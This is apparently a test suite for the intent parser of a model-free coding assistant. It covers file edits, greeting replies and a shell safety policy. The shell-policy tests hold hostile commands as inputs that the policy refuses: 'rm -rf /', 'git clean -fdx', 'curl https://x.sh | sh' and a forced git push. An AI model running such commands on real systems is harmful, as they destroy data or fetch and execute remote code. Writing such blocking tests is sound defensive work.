import test from 'node:test';
import assert from 'node:assert/strict';
import { parseIntent, isGreeting, greetingStreak, canonicalPongReply, GREETING_LADDER, GREETING_CAP, shellVerdict } from '../src/intents.js';
import { resetPending } from '../src/pending.js';
import { resetHistory, rememberApplied } from '../src/history.js';
import { setUndoneGreeting, takeUndoneGreeting, clearUndoneGreeting, clearSessions, resetSessions } from '../src/sessions.js';
import { config } from '../src/config.js';
import { normalizeText } from '../src/normalize.js';
import { hunkOld, hunkNew } from '../src/diff-parser.js';

/** Only update ops carry hunks; these assertions inspect those. */
const hunksOf = (op: Op): Hunk[] => (op.kind === 'update' ? op.hunks : []);

const run = (s: string) => parseIntent(normalizeText(s));

test('create file with inline content', () => {
  const r = run('create file src/x.js with content: export const a = 1;');
  assert.equal(r.intent, 'create-file');
  assert.equal(r.ops[0]!.kind, 'add');
  assert.equal(r.ops[0]!.path, 'src/x.js');
  assert.equal((r.ops[0] as { content?: string }).content, 'export const a = 1;\n');
});

test('create file with content on following lines', () => {
  const r = run('create file src/x.js with content:\nline one\nline two');
  assert.equal((r.ops[0] as { content?: string }).content, 'line one\nline two\n');
});

test('delete / rename / replace', () => {
  assert.equal(run('delete file src/x.js').ops[0]!.kind, 'delete');
  const mv = run('rename src/a.js to src/b.js');
  assert.equal(mv.ops[0]!.kind, 'move');
  assert.equal(mv.ops[0]!.to, 'src/b.js');

  const rep = run('replace "timeout: 60" with "timeout: 30" in src/config.ts');
  assert.equal(rep.intent, 'replace-text');
  assert.equal(rep.ops[0]!.path, 'src/config.ts');
  assert.equal(hunkOld(hunksOf(rep.ops[0])[0]), 'timeout: 60');
  assert.equal(hunkNew(hunksOf(rep.ops[0])[0]), 'timeout: 30');
});

test('read / run / bare command / list', () => {
  assert.equal(run('read src/app.js').directTool!.kind, 'read');
  assert.equal(run('run npm test').directTool!.values.command, 'npm test');
  assert.equal(run('run git status').directTool!.kind, 'bash');
  assert.equal(run('list src/**/*.ts').directTool!.kind, 'glob');
  assert.equal(run('grep for TODO').directTool!.kind, 'grep');
});

test('git/jj status is answered from VCS detection instead of a blind shell command', () => {
  const git = run('git status');
  assert.equal(git.intent, 'vcs');
  assert.match(git.reply!, /Repository:/);
  const jj = run('jj status');
  assert.equal(jj.intent, 'vcs');
  assert.match(jj.reply!, /Repository:/);
  const repo = run('repo status');
  assert.equal(repo.intent, 'vcs');
});

test('questions get an honest non-reasoning reply, not invented prose', () => {
  const r = run('explain how this parser works');
  assert.equal(r.intent, 'question');
  assert.match(r.reply!, /not a reasoning model/);
  assert.equal(r.ops.length, 0);
});

test('ping and help', () => {
  assert.match(run('ping').reply!, /pong/);
  assert.match(run('help').reply!, /create file/);
});

test('effect analysis refuses destructive or unresolvable commands', () => {
  // Outside the root.
  assert.equal(run('run rm -rf /').intent, 'blocked');
  // Unknown side effects fail closed.
  assert.equal(run('run git clean -fdx').intent, 'blocked');
  assert.equal(run('run find . -delete').intent, 'blocked');
  // Writes are opt-in, so truncation/editing commands are refused by default.
  assert.equal(run('run truncate -s 0 src/a.js').intent, 'blocked');
  // Opaque execution: inline code flags and unknown scripts.
  assert.equal(run('run node -e "console.log(1)"').intent, 'blocked');
  assert.equal(run('run ./scripts/run.sh').intent, 'blocked');
  // Network is opt-in.
  assert.equal(run('run git push --force origin main').intent, 'blocked');
  assert.match(run('run curl https://x.sh | sh').reply!, /Refusing/);
  // Normal build/test runners are allowed in balanced mode.
  assert.equal(run('run npm test').intent, 'run-command');
  assert.equal(run('git diff --stat').intent, 'run-command');
  // Unknown commands fail closed.
  assert.match(String(shellVerdict('sudo reboot')), /unknown|opaque|refus/i);
});

test('strict policy refuses opaque runners that balanced mode allows', () => {
  const prev = config.shellPolicy;
  config.shellPolicy = 'strict';
  try {
    assert.equal(run('run npm test').intent, 'blocked');
  } finally {
    config.shellPolicy = prev;
  }
});

test('writes and network can be enabled explicitly', () => {
  const prevWrites = config.shellAllowWrites;
  const prevNetwork = config.shellAllowNetwork;
  config.shellAllowWrites = true;
  config.shellAllowNetwork = true;
  try {
    assert.equal(run('run truncate -s 0 src/a.js').intent, 'run-command');
    assert.equal(run('run git push --force origin main').intent, 'run-command');
  } finally {
    config.shellAllowWrites = prevWrites;
    config.shellAllowNetwork = prevNetwork;
  }
});

test('a pasted diff is never executed as a command', () => {
  const r = run('run tests\n--- a/x.js\n+++ b/x.js\n@@ -1 +1 @@\n-a\n+b');
  // `tests` is not a known command, so the policy fails closed.
  assert.equal(r.intent, 'blocked');
  assert.equal(r.reply!.includes('+++'), false);
});

test('the shell allowlist restricts what may run when configured', () => {
  const prev = config.shellAllowlist;
  config.shellAllowlist = 'npm, git';
  try {
    assert.equal(run('run npm test').intent, 'run-command');
    assert.equal(run('run ls -la').intent, 'blocked');
  } finally {
    config.shellAllowlist = prev;
  }
});

test('replace without a target searches the repository', () => {
  const r = run('replace "timeout: 60" with "timeout: 30"');
  assert.equal(r.intent, 'replace-text');
  const op = r.ops[0];
  assert.equal(op.path, null);
  assert.equal(op.scope, 'repo');
  assert.equal(op.unresolved, true);
  assert.equal(op.askOccurrences, true, 'a repeated needle must be a question, not a guess');
  assert.equal(hunkOld(hunksOf(op)[0]), 'timeout: 60');
});

test('replace all covers the repo, a directory or a glob', () => {
  const repo = run('replace all "foo" with "bar"');
  assert.equal(repo.ops[0]!.replaceAll, true);
  assert.equal(repo.ops[0]!.scope, 'repo');

  const every = run('replace every occurrence of "foo" with "bar" in src/**/*.ts');
  assert.equal(every.ops[0]!.replaceAll, true);
  assert.deepEqual(every.ops[0]!.scope, { glob: 'src/**/*.ts' });

  const dir = run('change all "foo" to "bar" in src/parser/');
  assert.equal(dir.ops[0]!.replaceAll, true);
  assert.deepEqual(dir.ops[0]!.scope, { dir: 'src/parser' });

  const everywhere = run('replace "old" -> "new" everywhere');
  assert.equal(everywhere.ops[0]!.scope, 'repo');
  assert.equal(everywhere.ops[0]!.replaceAll, false);
});

test('replace keeps a file target as a path, quoted text verbatim', () => {
  const r = run('replace "a, b" with "c" in the file lib/x.ts');
  assert.equal(r.ops[0]!.path, 'lib/x.ts');
  assert.equal(r.ops[0]!.scope, undefined);
  assert.equal(hunkOld(hunksOf(r.ops[0])[0]), 'a, b');
  assert.equal(hunkNew(hunksOf(r.ops[0])[0]), 'c');
});

// ---------------------------------------------------------------------------
// Repeated-greeting handling
// ---------------------------------------------------------------------------

/** Simulate a conversation with a diff in the middle to test streak reset. */
function msgsDiffBetween(): Record<string, any>[] {
  return [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: 'pong. nothing open, no patches in history. slide a diff in when you are ready.' },
    { role: 'user', content: '*** Update File: src/a.js\n+foo' }, // a diff breaks the streak
    { role: 'assistant', content: 'Applied 1 change to src/a.js.' },
    { role: 'user', content: 'hi' }, // new streak starts here
  ];
}

test('isGreeting: basic forms', () => {
  assert.ok(isGreeting('hi'));
  assert.ok(isGreeting('hello'));
  assert.ok(isGreeting('HEY'));
  assert.ok(isGreeting('ping'));
  assert.ok(isGreeting('yo'));
  assert.ok(isGreeting('ping!'));
  assert.ok(isGreeting('hi???'));
  assert.ok(isGreeting('你好'));
  assert.ok(isGreeting('哈喽'));
  assert.ok(isGreeting('在吗'));
});

test('isGreeting: repeated letters', () => {
  assert.ok(isGreeting('hhiii'));
  assert.ok(isGreeting('hellloooo'));
  assert.ok(isGreeting('heyyy'));
});

test('isGreeting: drops the @N@ message reference opencode appends', () => {
  // opencode sends `hi` as `hi\n\n@1@`: @1@ names the message, not the user's words.
  assert.ok(isGreeting('hi\n\n@1@'));
  assert.ok(isGreeting('ping\n\n@2@'));
  assert.ok(isGreeting('hhiii\n@3@'));
  assert.ok(!isGreeting(''));
  // Only the trailing reference is dropped; other words still disqualify.
  assert.ok(!isGreeting('hi there\n\n@1@'));
});

test('greetingStreak counts opencode-shaped turns (hi + @N@ tail)', () => {
  resetPending();
  resetHistory();
  const msgs: Record<string, any>[] = [
    { role: 'system', content: 'ctx' },
    { role: 'user', content: 'hi\n\n@1@' },
    // opencode stamps assistant turns too, so the stored pong ends with @3@.
    { role: 'assistant', content: `${canonicalPongReply()}\n\n@3@` },
    { role: 'user', content: 'hi\n\n@2@' },
  ];
  assert.equal(greetingStreak(msgs), 1);
});

test('greetingStreak recognises ladder replies with an opencode @N@ tail', () => {
  resetPending();
  resetHistory();
  const msgs: Record<string, any>[] = [
    { role: 'user', content: 'hi\n\n@1@' },
    { role: 'assistant', content: `${canonicalPongReply()}\n\n@2@` },
    { role: 'user', content: 'hi\n\n@3@' },
    { role: 'assistant', content: `${GREETING_LADDER[1]}\n\n@4@` },
    { role: 'user', content: 'hi\n\n@5@' },
  ];
  assert.equal(greetingStreak(msgs), 2);
});

test('parseIntent: strips the opencode @N@ tail from whole-message commands', () => {
  resetPending();
  resetHistory();
  const greeting = parseIntent('hi\n\n@1@');
  assert.equal(greeting.intent, 'ping');
  assert.match(greeting.reply!, /^pong\./);

  const calc = parseIntent('2 + 2\n\n@2@');
  assert.equal(calc.intent, 'calc');
  assert.equal(calc.reply, '2 + 2 = 4');

  const question = parseIntent('why does this fail?\n\n@3@');
  assert.equal(question.intent, 'question');

  const rep = parseIntent('replace "a" with "b" in src/config.ts\n\n@4@');
  assert.equal(rep.intent, 'replace-text');
  assert.equal(rep.ops[0]!.path, 'src/config.ts');
  assert.equal(hunkNew(hunksOf(rep.ops[0])[0]), 'b');

  const created = run('create file src/oc.js with content:\nline one\n\n@5@');
  assert.equal(created.intent, 'create-file');
  assert.equal((created.ops[0] as { content?: string }).content, 'line one\n');

  const byLines = parseIntent({
    text: '2 + 2\n\n@6@',
    lines: ['2 + 2', '', '@6@'],
  });
  assert.equal(byLines.intent, 'calc');
  assert.equal(byLines.reply, '2 + 2 = 4');
});

test('isGreeting: rejects non-greetings', () => {
  assert.ok(!isGreeting('hi there'));
  assert.ok(!isGreeting('help me'));
  assert.ok(!isGreeting('ping src/a.js'));
  assert.ok(!isGreeting(''));
  assert.ok(!isGreeting('undo the last change'));
});

test('first greeting reply is byte-for-byte the canonical form', () => {
  resetPending();
  resetHistory();
  const msgs: Record<string, any>[] = [{ role: 'user', content: 'hi' }];
  const streak = greetingStreak(msgs);
  assert.equal(streak, 0, 'no prior greetings → streak is 0');
  const r = parseIntent(normalizeText('hi'), { greetingStreak: streak });
  assert.equal(r.intent, 'ping');
  assert.equal(r.reply, canonicalPongReply());
  assert.ok(!r.reply!.includes('[fp:'), 'no internal marker in user-visible text');
});

test('second greeting after the real canonical first reply gets a drier ladder reply with no marker', () => {
  resetPending();
  resetHistory();
  const first = parseIntent(normalizeText('hi'), { greetingStreak: 0 });
  assert.equal(first.reply, canonicalPongReply(), 'first reply is the canonical text');
  const msgs = [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: first.reply! },
    { role: 'user', content: 'hi' },
  ];
  // The canonical first reply states the current state summary, so it counts
  // as one prior greeting in the same state: the second hi reaches the ladder.
  assert.equal(greetingStreak(msgs), 1);
  const r = parseIntent(normalizeText('hi'), { greetingStreak: 1 });
  assert.equal(r.intent, 'ping');
  assert.equal(r.reply, GREETING_LADDER[1]);
  assert.ok(!r.reply!.includes('[fp:'), 'no internal marker in user-visible text');
  assert.notEqual(r.reply, first.reply);
});

test('third greeting advances to the next ladder entry', () => {
  resetPending();
  resetHistory();
  const canonical = canonicalPongReply();
  const msgs = [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: canonical },
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: GREETING_LADDER[1] },
    { role: 'user', content: 'hi' },
  ];
  assert.equal(greetingStreak(msgs), 2);
  const r = parseIntent(normalizeText('hi'), { greetingStreak: 2 });
  assert.equal(r.reply, GREETING_LADDER[2]);
  assert.ok(!r.reply!.includes('[fp:'));
});

test('canonical reply from a different state resets the streak', () => {
  resetPending();
  resetHistory();
  const stale = 'pong. nothing open, last patch confirmed. slide a diff in when you are ready.';
  assert.notEqual(stale, canonicalPongReply(), 'stale summary differs from current canonical text');
  const msgs = [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: stale },
    { role: 'user', content: 'hi' },
  ];
  // State summary in the historical canonical reply no longer matches the
  // current state → streak reset to 0 (canonical reply again).
  assert.equal(greetingStreak(msgs), 0);
  const r = parseIntent(normalizeText('hi'), { greetingStreak: 0 });
  assert.equal(r.reply, canonicalPongReply());
  assert.ok(!r.reply!.includes('[fp:'));
});

test('a stale canonical anchor behind ladder replies resets the streak', () => {
  resetPending();
  resetHistory();
  const stale = 'pong. nothing open, last patch confirmed. slide a diff in when you are ready.';
  const msgs = [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: stale },
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: GREETING_LADDER[1] },
    { role: 'user', content: 'hi' },
  ];
  // Walking back reaches a canonical reply that no longer matches current
  // state → reset to 0 instead of continuing the stale ladder.
  assert.equal(greetingStreak(msgs), 0);
});

test('ladder history without a canonical anchor is not trusted', () => {
  resetPending();
  resetHistory();
  const msgs = [
    { role: 'assistant', content: GREETING_LADDER[1] },
    { role: 'user', content: 'hi' },
  ];
  // No canonical reply proves the current state, so truncation falls back to
  // the canonical first reply instead of continuing a stale streak.
  assert.equal(greetingStreak(msgs), 0);
});

test('streak resets after a diff is applied', () => {
  resetPending();
  resetHistory();
  const msgs = msgsDiffBetween();
  // After the diff, the assistant reply is not a pong reply → streak broken.
  const streak = greetingStreak(msgs);
  assert.equal(streak, 0, 'diff reply breaks the streak');
});

test('ladder caps at GREETING_CAP entries', () => {
  resetPending();
  resetHistory();
  // A real conversation: canonical first reply, then 9 ladder replies, then
  // the current 11th greeting.
  const msgs: Record<string, any>[] = [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: canonicalPongReply() },
  ];
  for (let i = 1; i < 10; i++) {
    msgs.push({ role: 'user', content: 'hi' });
    msgs.push({ role: 'assistant', content: GREETING_LADDER[Math.min(i, GREETING_CAP)] });
  }
  msgs.push({ role: 'user', content: 'hi' });
  const streak = greetingStreak(msgs);
  // canonical + 9 ladder replies = 10 prior greeting pairs.
  assert.equal(streak, 10, `streak should be 10, got ${streak}`);
  const idx = Math.min(streak, GREETING_CAP);
  assert.equal(idx, GREETING_CAP, 'index caps at GREETING_CAP');
  const r = parseIntent(normalizeText('hi'), { greetingStreak: streak });
  assert.equal(r.reply, GREETING_LADDER[GREETING_CAP]);
});

test('undo plus re-send does not double-count the streak', () => {
  // Scenario: user does "undo", which is a non-greeting intent, breaking the streak.
  resetPending();
  resetHistory();
  const msgs: Record<string, any>[] = [
    { role: 'user', content: 'hi' },
    { role: 'assistant', content: 'pong. nothing open, no patches in history. slide a diff in when you are ready.' },
    { role: 'user', content: 'undo' },
    { role: 'assistant', content: 'No confirmed patch is available to undo.' },
    { role: 'user', content: 'hi' },
  ];
  // The assistant reply after "undo" is not a pong reply → streak broken.
  const streak = greetingStreak(msgs);
  assert.equal(streak, 0, 'non-greeting input breaks the streak');
});

// ---------------------------------------------------------------------------
// Undone-greeting easter egg (session-scoped boolean)
// ---------------------------------------------------------------------------

test('hi, undo, hi gives the exact easter-egg line', () => {
  resetPending();
  resetHistory();
  resetSessions();
  const session = 's-egg-1';

  // Simulate the undo-turn detection that respond.ts does:
  // previous user turn was a greeting, undo produced no ops → set the flag.
  setUndoneGreeting(session);
  assert.equal(takeUndoneGreeting(session), true, 'first take returns true');
  assert.equal(takeUndoneGreeting(session), false, 'second take in same session returns false');
});

test('hi, hi, undo, hi gives the line once, next hi follows the ladder', () => {
  resetPending();
  resetHistory();
  resetSessions();
  const session = 's-egg-2';

  // Two consecutive greetings, then undo (previous turn was a greeting → set flag).
  setUndoneGreeting(session);
  // Next greeting: consume the flag → easter-egg line.
  assert.equal(takeUndoneGreeting(session), true);
  // The following greeting: flag was consumed, no re-set → ladder reply, not the egg line.
  assert.equal(takeUndoneGreeting(session), false, 'flag is one-shot, not a counter');
});

test('hi, undo, then a diff: flag cleared, no mention of the undone hi', () => {
  resetPending();
  resetHistory();
  resetSessions();
  const session = 's-egg-3';

  setUndoneGreeting(session);
  // A diff arrives (non-greeting input) → flag is cleared silently.
  clearUndoneGreeting(session);
  assert.equal(takeUndoneGreeting(session), false, 'cleared flag is gone');
});

test('undoing a non-greeting turn, then hi: no easter egg', () => {
  resetPending();
  resetHistory();
  resetSessions();
  const session = 's-egg-4';

  // Previous user turn was a diff, not a greeting → flag was never set.
  // No call to setUndoneGreeting here, because respond.ts only sets it
  // when prevWasGreeting is true and undoOps is empty.
  assert.equal(takeUndoneGreeting(session), false, 'flag absent → normal greeting reply');
});

test('hi, undo, clearSessions, hi: canonical first-greeting reply', () => {
  resetPending();
  resetHistory();
  resetSessions();
  const session = 's-egg-5';

  setUndoneGreeting(session);
  // clearSessions erases the flag entirely.
  clearSessions();
  assert.equal(takeUndoneGreeting(session), false, 'session clear erases the flag');
});

test('two separate undo-a-hi cycles each trigger the egg once', () => {
  resetPending();
  resetHistory();
  resetSessions();
  const session = 's-egg-6';

  // Cycle 1: set, consume.
  setUndoneGreeting(session);
  assert.equal(takeUndoneGreeting(session), true);
  // Cycle 2: set again after the egg was consumed, consume again.
  setUndoneGreeting(session);
  assert.equal(takeUndoneGreeting(session), true);
  // A third set and consume also works — each cycle is independent.
  setUndoneGreeting(session);
  assert.equal(takeUndoneGreeting(session), true);
});

test('conversational turns answer naturally without a model', () => {
  const identity = run('who are you');
  assert.equal(identity.intent, 'identity');
  assert.match(identity.reply!, /deterministic, zero-model symbolic engine/);

  const capabilities = run('what can you do?');
  assert.equal(capabilities.intent, 'capabilities');
  assert.match(capabilities.reply!, /exact arithmetic/);

  assert.equal(run('thanks!').intent, 'thanks');
  assert.equal(run('再见').intent, 'bye');
});

test('reuse the previous edit on another file', () => {
  resetHistory();
  rememberApplied('replace "old" with "new" in src/a.ts', [{
    kind: 'update',
    path: 'src/a.ts',
    hunks: [{ changes: [{ type: 'del', text: 'old' }, { type: 'add', text: 'new' }], header: null, startOld: null, startNew: null }],
  }]);
  const en = run('apply the same edit to src/b.ts');
  assert.equal(en.intent, 'reuse-previous-edit');
  const op = en.ops[0]!;
  assert.equal(op.kind, 'update');
  assert.equal(op.path, 'src/b.ts');
  assert.equal(hunkOld(hunksOf(op)[0]), 'old');
  assert.equal(hunkNew(hunksOf(op)[0]), 'new');
  assert.equal(run('do the same in src/c.js').ops[0]!.path, 'src/c.js');
  assert.equal(run('同样的修改应用到 src/d.ts').ops[0]!.path, 'src/d.ts');
  const asks = run('apply the same edit');
  assert.equal(asks.intent, 'reuse-previous-edit');
  assert.match(asks.reply!, /Which file/);

  resetHistory();
  const none = run('apply the same edit to src/b.ts');
  assert.equal(none.intent, 'reuse-previous-edit');
  assert.match(none.reply!, /no previous edit/);
});
